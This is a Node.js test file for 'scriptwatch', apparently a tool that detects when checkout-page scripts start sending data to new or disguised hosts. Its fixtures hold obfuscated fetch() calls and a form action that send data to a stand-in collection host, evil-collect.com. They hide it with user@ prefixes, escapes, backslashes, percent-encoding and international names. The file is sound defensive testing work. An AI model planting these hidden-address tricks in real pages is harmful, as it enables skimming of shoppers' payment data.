'use strict';
// An address can be written so that a plain text search does not see where it goes: a user@
// part in front of the real host, JavaScript string escapes, backslashes the browser reads as
// slashes, an international name, a percent-encoded host. scriptwatch reads each one the way the
// browser's URL parser does. A new host named this way is CRITICAL; a known host named in a
// hidden form it was not named in before is HIGH. Both hold on every path that otherwise makes a
// change a note (a known vendor, bot protection, rebuilt per visit, --volatile, values only).
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const path = require('path');
const http = require('http');
const { spawn } = require('child_process');
const { addressScan, hostsIn } = require('../src/hosts');
const { compare } = require('../src');
const { reportFindings } = require('../src/csp');

const EVIL = 'evil-collect.com';
const FORMS = {
  'user@ in front of a known host': String.raw`fetch("https://cdn.known-vendor.com@evil-collect.com/c",{method:"POST",body:d})`,
  'user and password': String.raw`fetch("https://u:p@evil-collect.com:8443/c")`,
  '\\x escape': String.raw`fetch("\x68ttps://evil-collect.com/c")`,
  '\\u escape': String.raw`fetch("https://\u0065vil-collect.com/c")`,
  '\\u{} escape': String.raw`fetch("https://\u{65}vil-collect.com/c")`,
  'escaped dash': String.raw`fetch("https://evil\u002dcollect.com")`,
  'backslashes': String.raw`fetch("https:\\evil-collect.com/c")`,
  'percent-encoded host': 'fetch("https://%65vil-collect.com/c")',
  'international name': 'fetch("https://évil-collect.com/c")',
};
const hostFor = (name) => (name === 'international name' ? 'xn--vil-collect-99a.com' : EVIL);

test('each hidden form is read as the host a browser would contact', () => {
  for (const [name, code] of Object.entries(FORMS)) {
    const a = addressScan(code);
    assert.ok(a.hosts.has(hostFor(name)), `${name}: read ${[...a.hosts]}`);
    assert.ok(!a.hosts.has('cdn.known-vendor.com'), `${name}: kept the decoy host`);
    if (name !== 'international name') assert.ok(a.hidden.includes(EVIL), `${name}: not marked hidden`);
  }
  // Ordinary code is not hidden, and minified \/ slashes are ordinary.
  assert.deepStrictEqual(addressScan(String.raw`a("https:\/\/www.google.com\/x");b("https://cdn.example.com/a.js")`).hidden, []);
  assert.deepStrictEqual([...hostsIn('"https://cdn.example.com/a.js"')], ['cdn.example.com']);
});

const u = 'https://shop.example/checkout';
const row = (src, extra = {}) => ({ key: src, src, host: new URL(src).host, sha256: 'a', bytes: 10, shape: 'S1', names_hosts: [], ...extra });
const page = (sc) => ({ version: 3, pages: { [u]: { final_url: u, scripts: [sc], inline: [], inline_names_hosts: [], targets: [], csp: {}, headers: {}, read_twice: true } } });
const codesOf = (f) => f.filter(x => x.level !== 'info').map(x => x.level + ':' + x.code);
const QUIET = {
  'known vendor (Tag Manager)': ['https://www.googletagmanager.com/gtm.js?id=GTM-1', {}],
  'bot protection': ['https://shop.example/akam/13/59af23dc', {}],
  'rebuilt per visit': ['https://cdn.example/rot.js', { changes_every_load: true }],
  '--volatile': ['https://cdn.example/vol.js', {}],
  'values only (same shape)': ['https://cdn.example/same.js', {}],
};
function changed(sc, code, sameShape) {
  const a = addressScan(code);
  return { ...sc, sha256: 'b', bytes: 20, shape: sameShape ? sc.shape : 'S2', names_hosts: [...a.hosts].sort(), ...(a.hidden.length ? { hides_address: a.hidden } : {}) };
}

test('on every quiet path, a hidden new host is CRITICAL and a hidden known host is HIGH', async (t) => {
  for (const [pathName, [src, extra]] of Object.entries(QUIET)) {
    for (const [form, code] of Object.entries(FORMS)) {
      await t.test(`${pathName}: ${form}`, () => {
        const sc = row(src, extra);
        const lock = page(sc); lock.volatile = ['https://cdn.example/vol.js']; lock.strict = true;
        const now = page(changed(sc, code, pathName.includes('same shape')));
        assert.ok(codesOf(compare(lock, now)).some(c => c.startsWith('critical:')), codesOf(compare(lock, now)).join(','));
        if (form === 'international name') return;
        // The same host was already named in plain text: only the hiding is new.
        const known = page({ ...sc, names_hosts: [hostFor(form)] });
        known.volatile = lock.volatile;
        assert.deepStrictEqual(codesOf(compare(known, now)), ['high:script_hides_address']);
      });
    }
  }
});

test('a script added while the page runs, and code written into the page, follow the same rule', () => {
  const sc = row('https://bat.bing.com/p/action/1.js', { kind: 'runtime', names_hosts: [EVIL] });
  const lock = { ...page(sc), strict: true };
  const now = page(changed(sc, FORMS['user@ in front of a known host']));
  assert.deepStrictEqual(codesOf(compare(lock, now)), ['high:script_hides_address']);
  const p = (inline, hosts, hid) => ({ version: 3, pages: { [u]: { final_url: u, scripts: [], inline, inline_names_hosts: hosts, ...(hid ? { inline_hides_address: hid } : {}), targets: [], csp: {}, headers: {}, read_twice: true } } });
  const was = p([{ sha256: 'a', shape: 'S1', bytes: 1 }], [EVIL]);
  const a = addressScan(FORMS['\\x escape']);
  assert.ok(codesOf(compare(was, p([{ sha256: 'b', shape: 'S1', bytes: 1 }], [...a.hosts], a.hidden))).includes('high:inline_hides_address'));
});

test('browser reports and form or frame targets are read by the URL parser', () => {
  const r = (blocked) => ({ time: new Date().toISOString(), page: u, blocked, directive: 'connect-src', disposition: 'report' });
  const f = reportFindings({ pages: { [u]: { final_url: u, scripts: [{ src: 'https://cdn.known-vendor.com/a.js' }] } } }, [r('https://cdn.known-vendor.com@evil-collect.com/c'), r('https://cdn.known-vendor.com@evil-collect.com/c')]);
  assert.ok(f.some(x => x.level === 'critical' && /evil-collect\.com/.test(x.detail)), JSON.stringify(f));
});

const BIN = path.join(__dirname, '..', 'bin', 'scriptwatch.js');
const run = (args, cwd) => new Promise(res => { const c = spawn(process.execPath, [BIN, ...args], { cwd }); let out = ''; c.stdout.on('data', d => out += d); c.stderr.on('data', d => out += d); c.on('close', code => res({ code, out })); });

test('end to end on a local shop with --volatile and --strict: every form fails the run', async (t) => {
  const st = { body: 'track()', form: 'https://shop-local.test/pay' };
  const srv = http.createServer((req, res) => {
    if (req.url === '/vendor.js') { res.writeHead(200, { 'Content-Type': 'application/javascript' }); return res.end(st.body); }
    res.writeHead(200, { 'Content-Type': 'text/html' });
    res.end(`<html><body><script src="/vendor.js"></script><form action="${st.form}"></form></body></html>`);
  });
  await new Promise(r => srv.listen(0, '127.0.0.1', r));
  const url = `http://127.0.0.1:${srv.address().port}/`;
  try {
    for (const [form, code] of Object.entries(FORMS)) {
      await t.test(form, async () => {
        st.body = 'track()';
        const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'swhid-'));
        assert.strictEqual((await run(['init', url, '--allow-private', '--strict', '--volatile', url + 'vendor.js'], dir)).code, 0);
        st.body = 'track();' + code;
        const r = await run(['check', '--strict'], dir);
        assert.strictEqual(r.code, 1, r.out);
        assert.match(r.out, /CRITICAL/);
      });
    }
    await t.test('a form that posts through a user@ address', async () => {
      st.body = 'track()'; st.form = 'https://shop-local.test/pay';
      const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'swhid-'));
      assert.strictEqual((await run(['init', url, '--allow-private'], dir)).code, 0);
      st.form = 'https://shop-local.test@evil-collect.com/pay';
      const r = await run(['check'], dir);
      assert.strictEqual(r.code, 1, r.out);
      assert.match(r.out, /evil-collect\.com/);
    });
  } finally { srv.close(); }
});

test('served in two versions does not turn a hidden address into a note', async () => {
  const { confirmChanges } = require('../src');
  const sc = row('https://cdn.example/two.js', { names_hosts: [EVIL] });
  const lock = page(sc), now = page(changed(sc, FORMS['backslashes']));
  const f = await confirmChanges(lock, now, compare(lock, now), { allowPrivate: false });
  assert.deepStrictEqual(codesOf(f), ['high:script_hides_address']);
});
